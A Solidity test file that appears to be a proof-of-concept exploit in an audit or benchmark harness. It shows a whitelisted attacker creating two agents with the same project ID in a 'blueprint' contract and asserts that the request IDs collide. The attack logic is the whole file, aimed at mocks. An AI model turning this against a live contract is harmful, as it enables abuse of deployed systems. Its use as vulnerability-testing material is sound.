// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L07_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker;

    function _setup() private {
        attacker = address(0xB0B);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setup();

        bytes32 pid = bytes32(uint256(0x1234));
        string memory prop = "proposal";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(pid, prop, address(0), "url1", 1);

        bool ok;
        bytes32 req2;
        try blueprint.createAgentWithWhitelistUsers(pid, prop, address(0), "url2", 2) returns (bytes32 r) {
            ok = true;
            req2 = r;
        } catch {
            ok = false;
        }
        vm.stopPrank();

        assertTrue(ok, "second whitelist create reverted");
        assertEq(req1, req2, "requestID collision");
    }
}
